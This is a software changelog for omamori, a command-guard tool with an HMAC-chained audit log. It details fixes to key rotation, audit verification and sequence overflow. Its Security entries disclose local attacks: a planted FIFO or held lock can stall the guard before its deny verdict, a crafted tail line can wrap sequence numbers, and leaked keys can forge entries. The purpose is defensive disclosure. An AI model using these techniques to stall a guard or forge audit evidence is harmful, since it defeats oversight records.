  The three sample paths are not equally decidable, and the fix says so rather than forcing a verdict on each. A target naming a `protected_paths` entry escalates by component match, needing neither the filesystem nor the process directory, so that row is a real check — it now takes its target from the config's own first entry, making the assertion "the config declares this path, is it honoured". A path named by neither list is decidable from the lists, behind a gate for configs that do name it. But a `regenerable_paths` match only downgrades when the path *resolves* on the machine running the command, so that row reports what it observed and returns no verdict: forcing one would fail wherever the directory is simply absent, which is most places. The consequence worth stating is that **the exit code cannot flip on whether a directory happens to exist**.

  Rows whose gate is unmet say why instead of vanishing — a config with no enabled `rm` rule used to make three of them disappear from the output entirely. The `git-aware-evaluation` line, which reported configuration under a `PASS`, now says that is what it is.

  The `Fail` arm is not hypothetical: `protected_paths = ["."]` is a config a user can write and it can never match anything, because path normalisation removes `.` before the pattern is compared. That declaration now shows as `FAIL … expected block, got no override` and exits 1. Previously it printed `PASS`.

  The issue also reported the section as CWD-dependent. That half was already fixed — #175 itself threaded the resolved base into it (`6166bad`), so only the hardcoded status word remained.

- **Release builds now check integer overflow, and `audit verify` no longer mis-reports the high-water-mark at the top of the sequence range.** ([#456](https://github.com/yottayoshida/omamori/issues/456))

  `[profile.release]` did not exist, so release builds wrapped on overflow while the test suite — which runs on the dev profile, where the check is on by default — never saw it. That gap is what let the append path ship an unchecked increment on a sequence number read out of the log: every test touching it panicked in debug, so none was written to observe a wrap. `overflow-checks = true` closes the gap for the arithmetic no one has looked at yet.

  A panic is the safe direction on the hook path, where the installed wrapper maps any exit status other than 0 or 2 to exit 2 = Block with a recovery hint and pins 101 explicitly (ADR-0003). Directly-invoked subcommands have no wrapper — `main` only turns `Err` into exit 1 — so there a panic would be a bare crash. An arithmetic scan over production code (39 files, 21,294 lines) found no site where the flag changes behaviour: every subtraction is guarded, constant-folded, or range-bounded on a signed type, there are no `sum()`/`product()` calls, and `audit verify` / `test` / `config` / `break-glass` were exercised on a release build to confirm it. The whole suite also passes on the release profile.

  `verify_chain` held one such increment (`expected_seq = seq + 1`). It is only reachable in a state that requires the HMAC key, but the flag would have turned it into a panic on a chain that had just proved itself authentic — which `verify.rs` already has a documented stance against. `expected_seq` is now an `Option`, advanced with a checked increment, and `None` records that no successor number exists: the continuity check compares `Some(seq)` against it, so an entry following one numbered `u64::MAX` is reported as broken rather than accepted. Saturating instead would have let a *second* entry carrying `u64::MAX` satisfy the check, which a test now pins.

  The mark written after verification comes from the last seq actually verified rather than from `expected_seq - 1`. The derivation needed a `saturating_sub` to be safe and was short by one at the top of the range — and a mark one short is behind the chain, which is the shape `tail_truncated` looks for. Verifying a chain that ends at `u64::MAX` reported a truncated tail for a file nothing had been removed from.

- **A tail entry numbered at the `u64` limit no longer makes the next audit entry restart at `seq: 0`.** ([#456](https://github.com/yottayoshida/omamori/issues/456))

  `append()` numbered each entry by adding one to the `seq` on the tail line. That value is read off disk and the append path never authenticates it — `read_chain_state` requires only that `entry_hash` be a non-empty string — so one hand-written line sets it to anything, no HMAC key involved. At `u64::MAX` the addition has no representable result: a release build without `overflow-checks` wrapped it to `0`.

  Measured against a `47afb5d` release build with a byte-identical store: it wrote an entry numbered `0` after the planted tail and warned `audit log tail may have been truncated (seq 0 < high-water-mark 1)` — a truncation report for a file nothing had been removed from. Where the `.hwm` sidecar is itself unreadable or symlinked, the same wrapped value is written back as the new mark, lowering it to `0`.

  `ChainTailState::Ready` now carries the seq the next append takes rather than the tail's own, so the increment happens beside the range check that makes it valid and no arithmetic is left at the call site. A tail that admits no successor is reported separately and refused, in the shape the unrecognized-`chain_version` refusal already uses: an error naming the number observed, `strict` blocking the command as it does for any other unrecordable event, and the default mode warning without touching the block decision. The message does not call the line tampered, because nothing on this path authenticated it, and does not say who wrote it — omamori will itself write a `u64::MAX` entry when handed a tail numbered one below.

  Whether a successor exists is decided from `seq` alone and before `entry_hash`'s shape is checked. Review caught that the reverse order left a hole: a malformed entry is answered by restarting from genesis, which numbers the next entry `0`, so `seq: u64::MAX` paired with an empty `entry_hash` reached the same outcome without passing through the increment at all.

  `retention.rs`'s post-prune high-water-mark recomputation trusts unauthenticated `seq` values the same way and is **not** fixed here — the mark should follow authenticated entries only, which is [#461](https://github.com/yottayoshida/omamori/issues/461). Auto-prune is off by default, so that path does not run in a default install.

- **CLI tests no longer pass on the name of their own fixture directory.** ([#488](https://github.com/yottayoshida/omamori/issues/488))

  Four tests asserted that a message contained a word that also appeared in the sandbox directory they had just created. Every one of those commands quotes a path in its output, so the assertion was satisfied by the fixture's own name whatever the code printed — deleting the line under test left them green. Two could not be repaired by renaming the fixture at all: `contains("valid")` is equally satisfied by the failure verdict `invalid`, and `contains("move-to")` by the usage line every `config add` error carries. All four now assert on the diagnostic sentence itself, and each was confirmed to go red when that sentence is changed.

  `scripts/check-invariants.sh` gained a check for the class. The previous instance was written forty minutes after the identical bug had been fixed in a neighbouring test, which is the argument for a mechanical check over a remembered rule. It reads only assertions that consume `stderr`/`stdout`, since that is the mechanism — restricting it removed six false positives — and it asserts the size of what it scanned, so an empty corpus or a broken extraction cannot pass as a clean result.

- **The recovery instruction for an interrupted key rotation no longer sends the operator at a file that may be the only thing authenticating an epoch.** ([#487](https://github.com/yottayoshida/omamori/issues/487))

  Both the CLI message and `docs/FAQ.md` said, unconditionally, that while no `audit-secret` existed, moving the highest-numbered `.retired` file back restored the state from before the rotation — the FAQ with a `mv -n` command to run. That was written when creating the replacement was the last thing a rotation did. `write_epoch_record` now runs between the two renames, and two different failure points print this message: one leaves the record untouched, where the move really is a recovery, and one leaves it already advanced, where the same move takes away the only key that authenticates its own epoch's entries while the record keeps pointing past it. A single unconditional instruction is wrong on one of the two, and it was the destructive one.

  The store recovers without anybody touching a file — the next command that needs a signing key finds the handed-out epoch unbacked, claims a fresh number and creates a key under it, skipping the interrupted epoch. Both surfaces now say to leave the key files alone, state the cost of not doing so as possible rather than certain, and leave the distinction between the two shapes to the FAQ. Neither says what the next command will manage, which is the predictive shape [#478](https://github.com/yottayoshida/omamori/issues/478) removed.

- **A rotation on a store whose replacement never landed is no longer reported as an empty store.** ([#487](https://github.com/yottayoshida/omamori/issues/487))

  `audit key rotate` answered a missing active key with "no audit secret found — nothing to rotate". That is true of a fresh install and false here: retired key files, a recorded epoch, or a replacement waiting in `audit-secret.pending` each say a rotation reached at least its first rename. All three were already in hand — the directory scan runs before this check and returns them — and were being discarded in favour of the fixed wording. Read as "the store is empty", the message invites recreating it, which abandons the retired key.

  The refusal now quotes whichever of the three it observed, so each can be checked against the directory in front of the operator.

- **The guard against overwriting a retired key no longer misses a dangling symlink.** ([#486](https://github.com/yottayoshida/omamori/issues/486))

  The check used `Path::exists()`, which follows the link: a dangling symlink at the destination read as a free slot, and `fs::rename` replaced it without a word. It asks `symlink_metadata` now — the way the pending slot was already being checked — and refuses when it cannot tell either way rather than letting the rename decide.

  The message also says why the file it names may not be findable under that name. The destination epoch is `max(max_retired + 1, recorded)`, above every key the directory listing reported, so anything occupying it arrived under a spelling the listing rejects: a middle that is not a canonical decimal, or one differing only in case on a case-insensitive filesystem. Deciding this check from the listing instead would have made it vacuous — the listing can never hold the epoch being allocated.

- **A rotation that cannot create its replacement key no longer leaves the store without one.** ([#457](https://github.com/yottayoshida/omamori/issues/457))

  The replacement was minted *after* the active key had been renamed into its retired slot, so every way that mint can fail — a full disk, a missing `/dev/urandom`, an exhausted descriptor table — left a store with retired keys and no active one for the next command to recover from. The key is now built at `audit-secret.pending` before anything moves, and renamed into place last. Those failures now happen with the store untouched, and re-running is the whole remedy.

  What is left inside the window is rename → record → rename. What moved out of it is every way producing a key can fail: no entropy source, no free descriptor, no room for the 64 bytes. Directory-entry changes are a smaller surface and not an exempt one — `rename` still returns `ENOSPC` when the target directory cannot be extended — and a failure there is reported as an interrupted rotation, naming the file that moved.

- **A key file that could not be written completely no longer bricks the store.** ([#457](https://github.com/yottayoshida/omamori/issues/457))

  `create_secret` wrote its 64 hex characters and returned. If the write died partway — ENOSPC, EIO, a quota — a short `audit-secret` was left behind that nothing ever removed: `read_secret` rejects it on its length, and `create_secret` cannot replace it because it opens with `create_new`. The store had no usable key until a person deleted the file by hand. The write and its `fsync` are one step now, and the file is removed if either half of it fails.

- **Deleting a retired audit key no longer produces a permanent accusation of tampering.** ([#457](https://github.com/yottayoshida/omamori/issues/457))

  The key epoch was derived from the retired key files that happened to be present — `max_retired + 1` — so removing one walked the store's idea of the current epoch backwards. Three defects came out of that single inference, and all three close by recording the epoch instead of deducing it.

  **Removing the last retired key** made the store indistinguishable from one that never rotated, so `"default"` resolved to the *active* key: an id that exists, holding bytes that never signed the entry. Those entries failed their hash and `verify` reported tampering — exit 1, the strongest thing omamori says — permanently, since `ADR-0007` forbids rewriting them. They now report as cannot verify (exit 2), which is what actually became of them: the key is gone.

  **A rotation whose key was lost afterwards** had its number handed out a second time by the next append. Two different secrets then shared one `key_id`, and no verifier-side repair can untangle that — the id resolves and only the bytes are wrong — so those entries also read as tampering. The store now mints under the *next* number and records it, so no two keys can share a label. Epoch numbers may skip as a result; that costs nothing, and `u32` holds 4.29e9 of them against 104 for weekly rotation over two years.

  **A rotation on a store missing its low retired slots** filed the current key into a slot an earlier epoch already owned. The retired slot is now chosen from the recorded epoch rather than from the highest slot present.

  A fourth, found while writing the tests for the first three: deleting the *newest* retired key moved the active key's own label backwards, so entries written afterwards were labelled with an epoch whose slot the next rotation would then try to create.

- **The recovery instruction printed for an interrupted key rotation no longer destroys the key it is meant to protect.** ([#478](https://github.com/yottayoshida/omamori/issues/478), [#472](https://github.com/yottayoshida/omamori/issues/472))

  The warning said a new key "will be created", told the operator to act "before anything appends", and gave as its reason that the rotation "never got as far as creating a new key". All three described the future: the same call mints the replacement a few lines further down, which closes the window the second clause names and falsifies the third. Copying the retired key over `audit-secret` after that point overwrites the replacement's bytes while the retired count stays put, so the entries written in between resolve to the wrong key and `audit verify` reports the strongest thing it can say — permanently, since `ADR-0007` forbids rewriting them. Following the instruction was worse than ignoring it.

  The warning is now printed after the attempt to mint, and reports which of two things it then observed. If an active key is present, it says so, names the label entries from that point will carry, and says that copying a `.retired` file over it destroys them. If no key could be created — a directory that can be read and searched but not written denies it — it says that instead, and states what that costs: entries written in that window carry no HMAC while still being labelled with the next epoch, so once the fault is cleared and a key is minted under that label, they are checked against it, fail, and are reported as tampering. That outcome is not new and this release does not fix it; what changed is that omamori no longer tells the operator the opposite.

  **The condition also narrowed, which removes a false alarm on healthy stores.** It was "the active key could not be read", and `read_secret` fails thirteen ways — permission, symlink, non-regular file, oversize, bad hex. Only one of them, `NotFound`, means no key file is there. Measured on a store whose key was present, valid and untouched, with the data directory at mode `0400` (it lists completely and denies every `open` inside it): the previous release announced an interrupted rotation and named `audit-secret.1.retired` as the file to restore over the live key. A `chmod` that changed nothing about the keys produced an instruction that would have destroyed one.

  A second false statement went with it. `O_CREAT|O_EXCL` reporting `AlreadyExists` was being announced as an `audit secret race`; measured, it is produced by a dangling symlink, a live symlink, a FIFO, a directory, a mode-`000` file and a too-short key file, none of which involve a concurrent writer. It now says what was observed — something occupies the path and cannot be read as a key — which points at `ls -l` rather than at retrying.

  None of these strings was pinned by a test: each had exactly one occurrence in the repository, the line that printed it, so removing any of them left the suite green. They are pinned now, and `check-invariants.sh` reads the withdrawn wordings out of that test so they cannot return to `src/` unnoticed.

- **The key file named in an exit-2 recovery message was off by one.** ([#478](https://github.com/yottayoshida/omamori/issues/478))

  An entry naming `key-N` was reported as belonging to `audit-secret.{N-1}.retired`. Rotation renames the key it displaces into `audit-secret.{N}.retired` and reports it as `key-N`, so the two numbers are the same one; the function's own documentation said so, and its `"default"` branch (epoch 1 → `.1.retired`) was already right. One line disagreed with all of them, and a test pinned the disagreement.

  This message is only printed when the named epoch is *below* the store's ceiling — the case where an operator has been tidying the directory — so the file it named usually exists and holds a different epoch's key. Restoring it is a worse outcome than finding nothing. `key-0` and `key-1` now return no filename at all, matching what `is_writer_emitted_key_id` already says about them: epoch 1 is `"default"`, and `.0.retired` is a slot the directory scan refuses to read.

- **`audit verify` no longer decides "symlink attack" from the text of the path.** ([#478](https://github.com/yottayoshida/omamori/issues/478))

  The classification looked for `symlink` anywhere in the error, and every rejection `read_secret` builds ends with the path — so a store under a directory whose name contains that word took the attack branch, which returns before the key directory is examined at all. Measured on one store with the data directory unlistable and a non-regular file at the secret path: under a name containing `symlink` the answer was `audit secret path is not a regular file`, under any other name it was `HMAC secret unavailable`, and neither mentioned the unlistable directory that was actually blocking verification. `ErrorKind` cannot separate the two cases (both are `InvalidInput`); the prefix can, because the path is always last.

- **`omamori audit key rotate` no longer files the current key under a guessed epoch when it cannot read the key directory.** It refuses instead — before any key file is renamed or created — and exits 1 with the directory named and every key left where it was. (The best-effort `audit-secret.lock` may be created first; it holds no key material and is never read as a retired key.) ([#477](https://github.com/yottayoshida/omamori/issues/477), [#482](https://github.com/yottayoshida/omamori/issues/482))

  Measured before the fix, on a store at epoch 4 whose `.1`/`.2` retired keys had been tidied away and whose data directory was execute-but-not-read: rotation **succeeded**, moved the epoch-4 key into `audit-secret.1.retired`, and announced `New key ID: key-2` — an epoch `.3.retired` already covers. Neither warning it printed mentioned the key; both were about the record. Once the directory was readable again, entries signed by epoch 4 resolved to the wrong bytes and `verify` reported tampering — permanently, since `ADR-0007` forbids rewriting them, and with no attacker involved.

  The listing is now a value that either *is* a listing or says why it is not, and the number rotation needs is reachable only through the first. Every other reader of that scan already failed closed on it; rotation was the one consumer that took the number without asking, and the only one that changes the store. **A listing that stops partway now counts as no listing**: an error mid-enumeration ends the iteration in `std`, so skipping the failed entry did not drop one name — it dropped the entire unread remainder, silently, as a result that looks complete. For a key directory that is precisely where the highest epochs sort.

  Two smaller defects on the same three lines went with it. Rotation was flattening `read_secret`'s error, so a symlinked or non-regular secret reported as "no audit secret found — nothing to rotate" when the secret was right there; the scan now runs first, which also makes a mode-000 directory diagnose as unreadable rather than as missing. And rotation now says so when it could not take the key-store lock — non-fatal, since an unheld lock is a race window rather than a certainty, but no longer silent on the one operation whose exclusivity is a correctness requirement.

- **After upgrading, run `omamori audit verify` once.** It is the only way to learn whether your
  store was affected, and this release changes the answer in both directions: it stops reporting
  tampering on logs that were fine (below), and it stops reporting `intact` on entries it had not
  actually authenticated (see Security). Neither shows up until you run it.

- **`omamori audit key rotate` no longer breaks `omamori audit verify`.** Rotating the audit HMAC key even once made every subsequent `verify` return exit 1 `chain broken at entry #0`, permanently, with no way to recover — `ADR-0007` forbids rewriting existing entries, no `unrotate` exists, and the only remedy a user could reach unaided was deleting `audit.jsonl`. This shipped in v0.8.0 (2026-04-11) together with a changelog line claiming "Multi-key verification in `verify_chain()` — old entries verify against retired key"; **that statement was never true, across eight minor versions.** ([#457](https://github.com/yottayoshida/omamori/issues/457))

  **If you have a log in this state, it needs no re-audit.** The chain's cryptographic tamper-evidence (`docs/CONTRACT.md` G-2) was never broken — the failure was a *false positive*, not a missed detection. The verifier was recomputing the chain's genesis anchor with whichever key was currently active instead of the key the chain actually started with, so it rejected a first entry that was, and still is, authentic. Verified by measurement: on a rotated chain the fixed binary reports `intact`, and reports `chain broken` again the moment any entry in that same chain is altered — it distinguishes the two cases, where the old binary reported the same failure for both. Upgrading is sufficient; no `audit.jsonl` bytes are read or written differently, and nothing on disk is migrated.

  Three independent defects sat on this path, all instances of one shape — *a value signed with one key while labelled as, or checked against, another*:
  - The `genesis_hash` / `prune_genesis_hash` anchors were computed from the active secret rather than from the key each anchored entry names. This alone fires the instant a rotation happens, with no further activity required.
  - `build_prune_point` stamped `key_id: "default"` unconditionally while signing with the active key. After a rotation `"default"` names the *retired* key, so a prune point written post-rotation failed its own hash check. (Requires `[audit] retention_days > 0`, which is not the default.)
  - The prune-bind `target_hash` was written with the key active at prune time but recomputed by the verifier with the key of the *first retained entry* — a different epoch. This one survives fixing the previous two, and shows up at the first retained entry rather than at the prune point.

  A fourth instance was found in `AuditLogger::from_config`, which resolved the secret and the `key_id` through two independent directory reads; a rotation landing between them would mint one entry signed with the old key but labelled with the new id — unverifiable forever, and not repairable from the verifier side. Both are now one value (`SigningKey`).

- **A stray file next to the audit key no longer breaks verification.** Retired keys were counted by name match without parsing the index, so `audit-secret.bak.retired` — a name an operator naturally produces, since the rotation command prints the retired key's path — was counted as a rotation. Every entry written afterwards was labelled `key-2` while still signed by the same key, and the next real rotation skipped to `.2.retired`, leaving the sequential keyring probe to stop at the missing `.1` and lose the first epoch entirely. Suffixes that are not canonical decimal numbers are now ignored. ([#457](https://github.com/yottayoshida/omamori/issues/457))

- **A gap in the retired-key numbering no longer destroys a key.** With `.1.retired` and `.3.retired` present and `.2` missing, count-based numbering pointed the next rotation at `.3` and `fs::rename` overwrote it silently — the only copy of that epoch's key, gone, with every entry from it permanently unverifiable and nothing left on disk to say why. Numbering now derives from the highest index present, and rotation refuses to overwrite an existing retired key. ([#457](https://github.com/yottayoshida/omamori/issues/457))

- **A case-variant filename no longer breaks an unrotated store.** The keyring built `audit-secret.{n}.retired` and opened it, which on a case-insensitive filesystem (APFS default) succeeds for a file named `audit-secret.1.RETIRED` — a name the counting logic never saw. One such file made a host that had never rotated report `chain broken at #0`. The key directory is now enumerated with `read_dir` and names are matched as they are. ([#457](https://github.com/yottayoshida/omamori/issues/457))

### Security

- **Closed a false negative in `omamori audit verify`.** An entry naming a `key_id` absent from the keyring used to fall back to checking it against the *active* key. When that happened to be the signing key — the common case, since a stray `.retired` file shifts labels without changing which key signs — the entry passed, and the verifier reported `chain intact` about an entry it had not authenticated under the key that entry named. Measured against v0.16.0: exit 0 on a log containing such an entry. Verification now stops and reports it (exit 2, see Changed). ([#457](https://github.com/yottayoshida/omamori/issues/457))
- **A FIFO, directory or symlink planted at any file omamori reads no longer hangs it.** `open(O_RDONLY)` on a FIFO blocks until someone writes to it, which stalled not just `verify` but every hook-driven audit append — omamori stopped protecting anything, from one `mkfifo` in the data directory. Every read now goes through one helper (`atomic_file::open_read_regular`) that passes `O_NOFOLLOW | O_NONBLOCK`, checks the file type on the **opened descriptor** rather than on the path, and bounds the read there too. Checking the descriptor is what closes it: a `stat` followed by an `open` is a race, and these paths are re-read on every command, so an attacker gets unlimited attempts to win it. ([#457](https://github.com/yottayoshida/omamori/issues/457), [#468](https://github.com/yottayoshida/omamori/issues/468))

  Measured across seven commands × ten paths, before and after. `audit.jsonl.hwm` and `break-glass.json` hung `omamori hook-check` — **before it printed its deny verdict**, which hands the decision to the host's hook-timeout policy rather than omamori's; `config.toml` hung `doctor` and `status`. None of those three were among the five call sites originally identified, and none of them went through the shared open helper, which is the whole point: a check that lives on callers does not reach the next caller. Non-regular files are now refused by name (`… is a FIFO, not a regular file`) rather than read from, hung on, or silently treated as empty.

- **No omamori lock waits indefinitely.** Locks are taken with `LOCK_NB` and a bounded retry budget (100 × 5 ms), after which the key-store lock proceeds unlocked and the audit-log lock reports the contention. `flock` works on a read-only descriptor, so without this any local process able to open `audit.jsonl` or `audit-secret.lock` could hold a lock forever and stall `verify`, `doctor`, `report`, every guarded command, and `hook-check` — the last of these hanging *before* it prints its deny verdict, which hands the decision to the host's hook-timeout policy. Measured on all six surfaces. ([#457](https://github.com/yottayoshida/omamori/issues/457))

- **`omamori audit show | head` no longer prints `Broken pipe (os error 32)`.** Rust disables the default `SIGPIPE` handler, so a closed reader surfaced as an error and exit 1 for what is the ordinary way to read a long log. `audit show` and `audit unknown` now exit 0 when their reader goes away. ([#457](https://github.com/yottayoshida/omamori/issues/457))

- **Entries written while the key directory was unreadable are reported as unverifiable, not as tampering.** In that state omamori cannot tell which key epoch is active, so it records the entry with no HMAC. Labelling it `"default"` meant that once permissions were restored, `"default"` resolved, the recomputed hash did not match, and the entry read as tampering — permanently, since `ADR-0007` forbids rewriting it. Such entries now carry a reserved `key_id` that no keyring can hold, so they report as *cannot verify* with the actual reason. ([#457](https://github.com/yottayoshida/omamori/issues/457))
- **SECURITY.md now states what key rotation does and does not guarantee** (new "Key Rotation" section). In particular: `verify_chain` performs no monotonicity check on key epochs, so an attacker holding *any* past key — active or retired — can forge an entry that names that key and it will verify. Rotation limits which future entries a leaked key can produce; it does not invalidate a leaked key for forging entries labelled as its own epoch. Treat a leaked audit key as a permanent loss of tamper-evidence for the epochs it covers. This was already true before #457 and is unchanged by it; it had simply never been written down. ([#457](https://github.com/yottayoshida/omamori/issues/457))
- Fixing the genesis anchor (see Fixed) widens the accepted set by exactly one entry: an attacker holding only a retired key can now also forge a chain *head*, which the previous active-key-only anchor incidentally prevented. This is accepted deliberately and recorded in ADR-0008 — the protection was an implementation accident rather than a designed defense, it covered one entry out of a chain where every other position was already forgeable by the same attacker, and no version of the fix preserves it (verifying a rotation-spanning chain requires anchoring on the key the chain began with, which a forger can also name). A test pins the widened acceptance so it cannot change silently in either direction. ([#457](https://github.com/yottayoshida/omamori/issues/457))
- **New ADR-0008** (`docs/adr/0008-key-resolution-semantics-for-audit-chain-verification.md`): records the key-resolution semantics frozen for 1.0 — a value is verified with the key it names, `"default"` is an alias for epoch 1, a key we do not hold is *cannot verify* rather than *tampered*, and the verifier does not search the keyring for a key the entry did not name. ([#457](https://github.com/yottayoshida/omamori/issues/457))

- **SECURITY.md records the three residual risks 1.0 ships with, and each names its issue.** Key material is not zeroized, so key bytes survive in buffers that are dropped without being cleared — reaching them requires reading another process's memory as the same OS user, who can read `audit-secret` off the disk instead, so the boundary does not move ([#475](https://github.com/yottayoshida/omamori/issues/475)). The data directory itself gets none of the symlink care its contents do ([#486](https://github.com/yottayoshida/omamori/issues/486)). Self-protection rules match a protected verb at any argument position rather than at the verb position, which fails toward over-blocking and never toward a bypass ([#395](https://github.com/yottayoshida/omamori/issues/395)). The Dependabot audit note also gains its issue number ([#385](https://github.com/yottayoshida/omamori/issues/385)), which it had never carried. Naming each one makes the set countable from the document: for every open `security` issue, grep SECURITY.md for its number. ([#511](https://github.com/yottayoshida/omamori/pull/511))

- **Three claims in SECURITY.md were corrected rather than added to.** The parent-directory-symlink row offered `create_dir_all` being called by omamori itself as a mitigation, which rules out redirection to an attacker-named path and says nothing about a symlink already sitting at omamori's own path; `PROTECTED_FILE_PATTERNS` was offered without noting it is a hook-layer control that a direct OS operation never meets. Both claims are kept and scoped rather than dropped. Measurement also corrected the direction of the hazard: a *dangling* symlink at the data directory is not a silent redirect — `create_dir_all` returns `AlreadyExists` and creates nothing — while a symlink onto a directory that already exists passes quietly, and planting one needs write access to the parent rather than to the directory being replaced. Third, "the 7 built-in safety rules" understated the scope of Core Policy Immutability: fifteen rules carry `is_builtin` and all of them are equally immutable, the eight `omamori-*-block` rules having arrived with DI-13 after that section was written. ([#511](https://github.com/yottayoshida/omamori/pull/511))

- **A reachable over-block is now documented that was previously only a test comment.** `omamori audit show --rule key --action rotate` carries both `key` and `rotate` as flag values, which is enough for `match_all` to match the rotate guard and block a read-only command. The behaviour is pinned as accepted in the test corpus but had never appeared in SECURITY.md. ([#387](https://github.com/yottayoshida/omamori/issues/387), [#511](https://github.com/yottayoshida/omamori/pull/511))

## [0.16.0] - 2026-07-26

**Summary**: Closes out the two breaking-change items `docs/CONTRACT.md` named as planned before 1.0.0 (#175, #177). `context::normalize_path`/`evaluate_context` now require an explicit `base: &Path` (CWD-implicit resolution removed from Tier 1 path evaluation). The audit chain's `CHAIN_VERSION` flips to `2`, folding `wrapper_kind` and the four process-provenance fields (`pid`/`ppid`/`parent_process`/`cwd_hash`) into `entry_hash`'s HMAC protection on new entries, while every existing `chain_version: 1` entry remains verifiable byte-for-byte forever — no `audit.jsonl` bytes are ever rewritten. `brew`/`cargo install` binary users see one small CLI-visible change (`omamori explain` now prints the directory it evaluated against) and otherwise identical behavior; the breaking changes are Rust-library-API-only. This is a pre-1.0 verification release: the plan is to run it in production for a soak period — a real `audit.jsonl` spanning the upgrade boundary, automatic retention pruning, key rotation, and Homebrew/cargo binary coexistence, none of which CI can replicate — before cutting v1.0.0.

### Changed

- **BREAKING**: `context::normalize_path` and `context::evaluate_context` now require an explicit `base: &Path` argument instead of implicitly resolving relative paths against the process's current working directory. `context::resolve_path` is removed from the public API entirely (it had zero known callers, including on crates.io — reverse-dependency check via the crates.io API returned zero results). This closes the CWD-implicit path in Tier 1 (path-based) context evaluation and protected-file matching; Tier 2 (git-aware evaluation, `evaluate_git_context`) still spawns `git` without pinning its working directory and continues to depend on the child process inheriting the parent's CWD — out of scope for this change. A new `clippy.toml` (`disallowed-methods`) now bans `env::current_dir`/`env::set_current_dir` everywhere in the crate outside `context::process_base`, with one further named exception: `audit::provenance::ProcessProvenance::collect()` intentionally keeps its own direct `env::current_dir()` read (`#[allow(clippy::disallowed_methods)]`) because that value feeds the forensic `cwd_hash` field, which comes under the audit chain's HMAC protection as of the `CHAIN_VERSION` 2 entry below (#177 B3) and must not be rerouted through `process_base`'s different failure semantics. Every other call site was updated to pass the process's own CWD as `base`, verified byte-identical via characterization tests before and after, with one narrow behavioral exception (see Security below). The signature change itself affects only code depending on `omamori` as a library (`cargo install`/Homebrew binary users are unaffected) — see Added below for the one CLI-visible side effect. ([#175](https://github.com/yottayoshida/omamori/issues/175))
- **BREAKING**: `audit::AuditEvent` gains a new public field, `wrapper_kind: Option<String>` (present only for `BlockStructural`/materialize verdicts triggered by a transparent shell wrapper, e.g. `env`/`sudo`; `None` everywhere else, omitted from JSON when `None`), and is now marked `#[non_exhaustive]` (zero known reverse dependencies on crates.io, verified via the crates.io API). `#[non_exhaustive]` blocks cross-crate exhaustive struct-literal construction and exhaustive destructuring without `..` — it does not restrict field reads or `Deserialize`-based construction, so `audit.jsonl` remains readable by older/newer omamori binaries interchangeably regardless of this attribute. `wrapper_kind` promotes the wrapper name that was previously only embedded in `detection_layer`'s `"layer2:pipe-to-shell:{wrapper}"` suffix (which is unchanged and still present) to its own first-class field. `CHAIN_VERSION` stayed at `1` at the point this specific field landed (#177 B2) — `wrapper_kind` was not yet part of the HMAC-hashed `HashableEvent`, so a same-user attacker with direct `audit.jsonl` write access could alter it without `omamori audit verify` flagging it; the hashed `detection_layer` suffix was the only tamper-evident copy of the same fact. The `CHAIN_VERSION` 2 entry below (#177 B3) folds `wrapper_kind` into the hash on `chain_version: 2` entries — this v1-only exposure is now permanent (v1 entries never retroactively gain protection) rather than temporary. See SECURITY.md's "Channel separation" section and ADR-0006's 2026-07-25/2026-07-26 updates. ([#177](https://github.com/yottayoshida/omamori/issues/177))
- `CHAIN_VERSION` is now `2` (previously `1`) — the audit chain's HMAC-protected `entry_hash` now additionally covers `wrapper_kind` and the four process-provenance fields (`pid`/`ppid`/`parent_process`/`cwd_hash`, added unprotected in v0.13.1's #420) on any entry that declares `chain_version: 2`. **Not a breaking change under this project's [breaking-change policy](docs/CONTRACT.md#breaking-change-policy)**: every existing `chain_version: 1` entry remains verifiable byte-for-byte, forever — `omamori audit verify`/`report`/`doctor` dispatch per-entry on each entry's own declared `chain_version`, and existing `audit.jsonl` bytes are never rewritten (new: ADR-0007). A log spanning the upgrade boundary (the common case for every existing installation) is a permanent, expected mix of `chain_version: 1` and `chain_version: 2` entries, not a transitional state — `omamori audit verify`'s success message now shows a `(N v1 + M v2)` breakdown whenever a log actually contains both. The corresponding cost is permanent, not transitional either: a same-user attacker can still alter `pid`/`ppid`/`parent_process`/`cwd_hash`/`wrapper_kind` on any `chain_version: 1` entry undetected (Design A, ADR-0006) — this residual risk does not shrink over time, since v1 entries already on disk never become v2. See SECURITY.md's "Process Provenance" and "Channel separation" sections (updated) for the full v1/v2 split, and ADR-0006/ADR-0007 for the design rationale. ([#177](https://github.com/yottayoshida/omamori/issues/177))
- **BREAKING**: `audit::VerifyResult` gains two new public fields, `v1_entries: u64` and `v2_entries: u64` (per-version entry tallies backing the mixed-counter CLI message below), and is now marked `#[non_exhaustive]` (zero known reverse dependencies on crates.io, verified via the crates.io API — same precedent #177 B2 set for `AuditEvent`). `#[non_exhaustive]` blocks cross-crate exhaustive struct-literal construction and exhaustive destructuring without `..`; `VerifyResult` also gains `#[derive(Default)]` as the supported construction path. (QA Phase 8, [#177](https://github.com/yottayoshida/omamori/issues/177) B3)

### Added

- **`omamori explain` now prints the directory the command was evaluated against**: a new `evaluated relative to: <path>` line in human-readable output, and an `evaluated_relative_to` field in `--json` output. This is a direct, minor user-visible consequence of #175's `base: &Path` plumbing — previously this directory was resolved implicitly and never surfaced. No change to any block/allow verdict. ([#175](https://github.com/yottayoshida/omamori/issues/175))
- **New `invariants-check` CI invariant #2**: verifies `clippy.toml` is tracked by git and still bans both `std::env::current_dir` and `std::env::set_current_dir`, so an accidental `git rm`/omission or a bad merge that drops one of the two bans is caught in CI instead of `cargo clippy` silently having nothing left to check against. ([#175](https://github.com/yottayoshida/omamori/issues/175))
- **`omamori audit verify` gains exit code 4** (in addition to the existing 0/1/2/3) for an audit-chain entry declaring a `chain_version` this binary doesn't recognize (a future format, or a downgrade after a newer entry was written). This is reported distinctly from tampering (exit 1) across `verify`/`report`/`doctor` — an unrecognized version is not, by itself, evidence of tampering. `[audit] strict = true` now blocks the triggering command when the audit-chain tail can't be recorded for this reason, the same as it already does for any other unrecordable event (secret unavailable, disk full, permissions). `CHAIN_VERSION` was unchanged (still `1`) at the point this exit-code-4 handling landed (#177 B1) — it only added handling for a version *other* binaries or future releases might write; every existing v1 chain verified byte-identically to before. (`CHAIN_VERSION` is `2` as of the entry below, #177 B3 — the same exit-4 handling now also covers any version this binary doesn't recognize, `3` and up.) See SECURITY.md's new "Forward-Unknown Chain Versions" section for the accepted residual risk: a same-user attacker who can already write `audit.jsonl` can plant one such entry ahead of a real deletion/reorder/truncation to soften that report from exit 1 to exit 4, but cannot destroy the evidence (the high-water-mark is preserved untouched) or hide anything earlier in the file, and detection resumes in full once the planted entry is removed. 